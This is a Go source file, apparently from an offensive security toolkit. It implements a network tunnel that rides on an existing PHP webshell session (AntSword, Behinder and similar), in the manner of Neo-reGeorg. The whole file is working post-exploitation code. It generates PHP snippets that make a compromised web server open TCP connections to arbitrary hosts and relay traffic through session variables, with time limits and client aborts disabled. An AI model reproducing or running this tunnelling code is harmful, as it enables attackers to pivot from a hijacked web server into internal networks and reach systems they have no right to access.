package tunnel

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/chu0119/pojun/webshell"
)

// PHPWebshellBackend implements Backend by evaluating PHP snippets through an
// existing PHP webshell session (AntSword PHP / Behinder PHP AES+XOR / phpenc).
//
// Design (inspired by Neo-reGeorg): a marked TCP connection is opened by a
// long-running PHP Eval request that keeps the socket in a local variable and
// polls PHP session buffers for writes/reads; subsequent short Eval requests
// exchange base64 chunks via $_SESSION keys and a session cookie kept by the
// caller's HTTP cookie jar. No extra tunnel script is uploaded — the existing
// webshell's Eval capability is the transport.
type PHPWebshellBackend struct {
	client webshell.Client
	ctx    context.Context
	cancel context.CancelFunc

	mu     sync.Mutex
	conns  map[string]*phpBackendConn
	closed atomic.Bool
}

type phpBackendConn struct {
	mark    string
	cancel  context.CancelFunc
	done    chan struct{}
	evalErr error
}

// NewPHPWebshellBackend wraps a webshell client (configured with a cookie jar
// HTTP client by the caller, required for PHP session persistence).
func NewPHPWebshellBackend(client webshell.Client) *PHPWebshellBackend {
	ctx, cancel := context.WithCancel(context.Background())
	return &PHPWebshellBackend{
		client: client,
		ctx:    ctx,
		cancel: cancel,
		conns:  map[string]*phpBackendConn{},
	}
}

func validateTunnelMark(mark string) error {
	if len(mark) < 8 || len(mark) > 32 {
		return errors.New("invalid tunnel mark")
	}
	for _, c := range mark {
		if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')) {
			return errors.New("invalid tunnel mark character")
		}
	}
	return nil
}

func tunnelB64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func phpTunnelInitCode() string {
	return "/*ctfp-tun:init*/if(!function_exists('session_start')){echo 'TUNERR:no-session';exit;}$ok=@session_start();if(session_id()===''){echo 'TUNERR:session-failed';exit;}$_SESSION['ctfp_tun_ping']='ok';@session_write_close();echo 'TUNOK:';"
}

func phpTunnelVerifyCode() string {
	return "/*ctfp-tun:verify*/@session_start();$v=isset($_SESSION['ctfp_tun_ping'])?$_SESSION['ctfp_tun_ping']:'';@session_write_close();echo 'TUNVERIFY:'.$v;"
}

func phpTunnelConnectCode(mark, host string, port int) string {
	m := mark
	return fmt.Sprintf(`/*ctfp-tun:connect:%[1]s*/@session_start();
$_SESSION['st_%[1]s']='connecting';$_SESSION['run_%[1]s']=false;$_SESSION['wb_%[1]s']='';$_SESSION['rb_%[1]s']='';
@session_write_close();
$host=base64_decode('%[2]s');$port=%[3]d;
$res=@fsockopen($host,$port,$errno,$errstr,5);
if($res===false){
 @session_start();$_SESSION['st_%[1]s']='fail';$_SESSION['run_%[1]s']=false;@session_write_close();echo 'TUNERR:connect';
}else{
 @session_start();$_SESSION['st_%[1]s']='ok';$_SESSION['run_%[1]s']=true;@session_write_close();
 @stream_set_blocking($res,false);@ignore_user_abort(true);@set_time_limit(0);
 while(true){
  @session_start();
  $run=!empty($_SESSION['run_%[1]s']);
  $wb=isset($_SESSION['wb_%[1]s'])?$_SESSION['wb_%[1]s']:'';
  $_SESSION['wb_%[1]s']='';
  @session_write_close();
  if(!$run){break;}
  if($wb!==''){
   $n=@fwrite($res,$wb);
   if($n===false||$n<=0){
    @session_start();$_SESSION['wb_%[1]s']=$wb.(isset($_SESSION['wb_%[1]s'])?$_SESSION['wb_%[1]s']:'');@session_write_close();
   }elseif($n<strlen($wb)){
    @session_start();$_SESSION['wb_%[1]s']=substr($wb,$n).(isset($_SESSION['wb_%[1]s'])?$_SESSION['wb_%[1]s']:'');@session_write_close();
   }
  }
  $rb='';
  while(true){
   $chunk=@fread($res,8192);
   if($chunk===false||$chunk===''){break;}
   $rb.=$chunk;
   if(strlen($rb)>=131072){break;}
  }
  if($rb!==''){
   @session_start();$_SESSION['rb_%[1]s']=(isset($_SESSION['rb_%[1]s'])?$_SESSION['rb_%[1]s']:'').$rb;@session_write_close();
  }
  if(@feof($res)){
   @session_start();$_SESSION['run_%[1]s']=false;$_SESSION['st_%[1]s']='closed';@session_write_close();
   break;
  }
  @usleep(20000);
 }
 @fclose($res);
 @session_start();$_SESSION['run_%[1]s']=false;if(!isset($_SESSION['st_%[1]s'])||$_SESSION['st_%[1]s']==='ok'){$_SESSION['st_%[1]s']='closed';}@session_write_close();
 echo 'TUNOK:closed';
}`, m, tunnelB64(host), port)
}

func phpTunnelStatusCode(mark string) string {
	return fmt.Sprintf("/*ctfp-tun:status:%[1]s*/@session_start();$st=isset($_SESSION['st_%[1]s'])?$_SESSION['st_%[1]s']:'';$run=!empty($_SESSION['run_%[1]s']);@session_write_close();echo 'TUNST:'.$st.':'.($run?'1':'0');", mark)
}

func phpTunnelReadCode(mark string) string {
	return fmt.Sprintf(`/*ctfp-tun:read:%[1]s*/@session_start();
$st=isset($_SESSION['st_%[1]s'])?$_SESSION['st_%[1]s']:'';
$run=!empty($_SESSION['run_%[1]s']);
$d=isset($_SESSION['rb_%[1]s'])?$_SESSION['rb_%[1]s']:'';
$_SESSION['rb_%[1]s']='';
if(strlen($d)>65536){$_SESSION['rb_%[1]s']=substr($d,65536);$d=substr($d,0,65536);}
@session_write_close();
if($st==='fail'){echo 'TUNERR:connect';}
elseif($d!==''){echo 'TUNOK:'.base64_encode($d);}
elseif($run){echo 'TUNOK:';}
else{echo 'TUNCLOSED:';}`, mark)
}

func phpTunnelWriteCode(mark string, data []byte) string {
	return fmt.Sprintf(`/*ctfp-tun:write:%[1]s*/@session_start();
$run=!empty($_SESSION['run_%[1]s']);
$len=isset($_SESSION['wb_%[1]s'])?strlen($_SESSION['wb_%[1]s']):0;
if(!$run){@session_write_close();echo 'TUNCLOSED:';}
elseif($len>1048576){@session_write_close();echo 'TUNBUSY:';}
else{$d=base64_decode('%[2]s');$_SESSION['wb_%[1]s']=(isset($_SESSION['wb_%[1]s'])?$_SESSION['wb_%[1]s']:'').$d;@session_write_close();echo 'TUNOK:';}`,
		mark, base64.StdEncoding.EncodeToString(data))
}

func phpTunnelDisconnectCode(mark string) string {
	return fmt.Sprintf("/*ctfp-tun:disconnect:%[1]s*/@session_start();$_SESSION['run_%[1]s']=false;$_SESSION['st_%[1]s']='closed';$_SESSION['wb_%[1]s']='';$_SESSION['rb_%[1]s']='';@session_write_close();echo 'TUNOK:';", mark)
}

func parseTunnelMarker(out string) (kind, data string, ok bool) {
	for _, m := range []string{"TUNOK:", "TUNCLOSED:", "TUNERR:", "TUNBUSY:", "TUNST:", "TUNVERIFY:"} {
		if i := strings.Index(out, m); i >= 0 {
			return strings.TrimSuffix(m, ":"), strings.TrimSpace(out[i+len(m):]), true
		}
	}
	return "", "", false
}

func (b *PHPWebshellBackend) Ping(ctx context.Context) error {
	if b == nil || b.client == nil {
		return errors.New("缺少 Webshell 客户端")
	}
	if b.closed.Load() {
		return ErrBackendClosed
	}
	if _, ok := ctx.Deadline(); !ok {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, 10*time.Second)
		defer cancel()
	}
	out, err := b.client.Eval(ctx, phpTunnelInitCode())
	if err != nil {
		if errors.Is(err, webshell.ErrUnsupported) {
			return fmt.Errorf("该 Webshell 会话类型不支持 PHP Eval 隧道: %w", err)
		}
		return err
	}
	kind, data, ok := parseTunnelMarker(out)
	if !ok {
		return fmt.Errorf("目标未返回隧道标记: %s", snippetText(out, 160))
	}
	if kind == "TUNERR" {
		return fmt.Errorf("目标 PHP 会话初始化失败: %s", data)
	}
	if kind != "TUNOK" {
		return fmt.Errorf("目标隧道初始化响应异常: %s", snippetText(out, 160))
	}
	vout, err := b.client.Eval(ctx, phpTunnelVerifyCode())
	if err != nil {
		return fmt.Errorf("PHP Session 校验失败: %w", err)
	}
	vkind, vdata, vok := parseTunnelMarker(vout)
	if !vok || vkind != "TUNVERIFY" || vdata != "ok" {
		return fmt.Errorf("PHP Session 未保持（目标会话 Cookie 或 session 存储不可用，无法建立隧道）")
	}
	return nil
}

func (b *PHPWebshellBackend) Connect(ctx context.Context, mark, host string, port int) error {
	if b == nil || b.client == nil {
		return errors.New("缺少 Webshell 客户端")
	}
	if b.closed.Load() {
		return ErrBackendClosed
	}
	if err := validateTunnelMark(mark); err != nil {
		return err
	}
	connCtx, cancel := context.WithTimeout(b.ctx, 2*time.Hour)
	pc := &phpBackendConn{mark: mark, cancel: cancel, done: make(chan struct{})}
	b.mu.Lock()
	if b.closed.Load() {
		b.mu.Unlock()
		cancel()
		return ErrBackendClosed
	}
	if _, exists := b.conns[mark]; exists {
		b.mu.Unlock()
		cancel()
		return fmt.Errorf("duplicate tunnel mark")
	}
	b.conns[mark] = pc
	b.mu.Unlock()

	code := phpTunnelConnectCode(mark, host, port)
	go func() {
		defer close(pc.done)
		_, pc.evalErr = b.client.Eval(connCtx, code)
	}()

	deadline := time.Now().Add(10 * time.Second)
	if d, ok := ctx.Deadline(); ok && d.Before(deadline) {
		deadline = d
	}
	for {
		if ctx.Err() != nil {
			b.dropConn(mark, cancel)
			return ctx.Err()
		}
		sctx, scancel := context.WithTimeout(ctx, 4*time.Second)
		out, err := b.client.Eval(sctx, phpTunnelStatusCode(mark))
		scancel()
		if err == nil {
			if kind, data, ok := parseTunnelMarker(out); ok && kind == "TUNST" {
				st := strings.SplitN(data, ":", 2)[0]
				switch st {
				case "ok":
					return nil
				case "fail":
					b.dropConn(mark, cancel)
					return fmt.Errorf("目标主机无法连接 %s:%d", host, port)
				case "closed":
					b.dropConn(mark, cancel)
					return fmt.Errorf("目标连接 %s:%d 已关闭", host, port)
				}
			}
		}
		select {
		case <-pc.done:
			// Long connect request returned before reporting ok; check final state.
			fout, ferr := b.client.Eval(context.Background(), phpTunnelStatusCode(mark))
			if ferr == nil {
				if kind, data, ok := parseTunnelMarker(fout); ok && kind == "TUNST" {
					if st := strings.SplitN(data, ":", 2)[0]; st == "ok" {
						return nil
					}
				}
			}
			b.dropConn(mark, cancel)
			if pc.evalErr != nil {
				return fmt.Errorf("目标连接失败: %w", pc.evalErr)
			}
			return fmt.Errorf("目标连接 %s:%d 失败", host, port)
		case <-time.After(30 * time.Millisecond):
		}
		if time.Now().After(deadline) {
			b.dropConn(mark, cancel)
			return fmt.Errorf("等待目标连接 %s:%d 超时", host, port)
		}
	}
}

func (b *PHPWebshellBackend) Read(ctx context.Context, mark string) ([]byte, bool, error) {
	if b == nil || b.client == nil {
		return nil, false, errors.New("缺少 Webshell 客户端")
	}
	if b.closed.Load() {
		return nil, true, ErrBackendClosed
	}
	if err := validateTunnelMark(mark); err != nil {
		return nil, false, err
	}
	out, err := b.client.Eval(ctx, phpTunnelReadCode(mark))
	if err != nil {
		return nil, false, err
	}
	kind, data, ok := parseTunnelMarker(out)
	if !ok {
		return nil, false, fmt.Errorf("隧道读取响应格式异常: %s", snippetText(out, 160))
	}
	switch kind {
	case "TUNOK":
		if data == "" {
			return nil, false, nil
		}
		raw, derr := base64.StdEncoding.DecodeString(data)
		if derr != nil {
			// tolerate trailing whitespace/suffix by decoding the first token
			if i := strings.IndexAny(data, " \r\n\t"); i > 0 {
				raw, derr = base64.StdEncoding.DecodeString(data[:i])
			}
		}
		if derr != nil {
			return nil, false, fmt.Errorf("隧道数据解码失败: %w", derr)
		}
		return raw, false, nil
	case "TUNCLOSED":
		return nil, true, nil
	case "TUNERR":
		return nil, false, errors.New("remote connect failed")
	default:
		return nil, false, fmt.Errorf("隧道读取返回异常: %s %s", kind, data)
	}
}

func (b *PHPWebshellBackend) Write(ctx context.Context, mark string, data []byte) error {
	if b == nil || b.client == nil {
		return errors.New("缺少 Webshell 客户端")
	}
	if b.closed.Load() {
		return ErrBackendClosed
	}
	if err := validateTunnelMark(mark); err != nil {
		return err
	}
	for len(data) > 0 {
		chunk := data
		if len(chunk) > 16*1024 {
			chunk = chunk[:16*1024]
		}
		if err := b.writeChunk(ctx, mark, chunk); err != nil {
			return err
		}
		data = data[len(chunk):]
	}
	return nil
}

func (b *PHPWebshellBackend) writeChunk(ctx context.Context, mark string, chunk []byte) error {
	code := phpTunnelWriteCode(mark, chunk)
	for {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if b.closed.Load() {
			return ErrBackendClosed
		}
		out, err := b.client.Eval(ctx, code)
		if err != nil {
			return err
		}
		kind, payload, ok := parseTunnelMarker(out)
		if !ok {
			return fmt.Errorf("隧道写入响应格式异常: %s", snippetText(out, 160))
		}
		switch kind {
		case "TUNOK":
			return nil
		case "TUNCLOSED":
			return ErrBackendClosed
		case "TUNBUSY":
			select {
			case <-time.After(20 * time.Millisecond):
				continue
			case <-ctx.Done():
				return ctx.Err()
			}
		default:
			return fmt.Errorf("隧道写入失败: %s %s", kind, payload)
		}
	}
}

func (b *PHPWebshellBackend) Disconnect(ctx context.Context, mark string) error {
	if b == nil || b.client == nil {
		return nil
	}
	if err := validateTunnelMark(mark); err != nil {
		return err
	}
	b.mu.Lock()
	pc := b.conns[mark]
	delete(b.conns, mark)
	b.mu.Unlock()

	_ = ctx // disconnect uses a bounded background context so teardown works after caller cancel
	dctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	_, _ = b.client.Eval(dctx, phpTunnelDisconnectCode(mark))
	cancel()
	if pc != nil {
		if pc.cancel != nil {
			pc.cancel()
		}
		select {
		case <-pc.done:
		case <-time.After(200 * time.Millisecond):
		}
	}
	return nil
}

func (b *PHPWebshellBackend) dropConn(mark string, cancel context.CancelFunc) {
	b.mu.Lock()
	if pc, ok := b.conns[mark]; ok {
		delete(b.conns, mark)
		if pc.cancel != nil {
			pc.cancel()
		}
	}
	b.mu.Unlock()
	if cancel != nil {
		cancel()
	}
}

// Close cancels all long-lived connect requests, sends best-effort disconnect
// commands for active marks, and releases backend state.
func (b *PHPWebshellBackend) Close() error {
	if b == nil {
		return nil
	}
	if !b.closed.CompareAndSwap(false, true) {
		return nil
	}
	if b.cancel != nil {
		b.cancel()
	}
	b.mu.Lock()
	marks := make([]string, 0, len(b.conns))
	for mark, pc := range b.conns {
		marks = append(marks, mark)
		if pc.cancel != nil {
			pc.cancel()
		}
	}
	b.conns = map[string]*phpBackendConn{}
	b.mu.Unlock()
	if b.client == nil || len(marks) == 0 {
		return nil
	}
	var wg sync.WaitGroup
	for _, mark := range marks {
		wg.Add(1)
		go func(m string) {
			defer wg.Done()
			ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
			defer cancel()
			_, _ = b.client.Eval(ctx, phpTunnelDisconnectCode(m))
		}(mark)
	}
	done := make(chan struct{})
	go func() { wg.Wait(); close(done) }()
	select {
	case <-done:
	case <-time.After(3 * time.Second):
	}
	return nil
}

func snippetText(s string, max int) string {
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > max {
		return s[:max] + "…"
	}
	return s
}

// DescribeConnectError formats a connect failure with address context.
func DescribeConnectError(host string, port int, err error) string {
	if err == nil {
		return ""
	}
	return "连接 " + host + ":" + strconv.Itoa(port) + " 失败: " + err.Error()
}
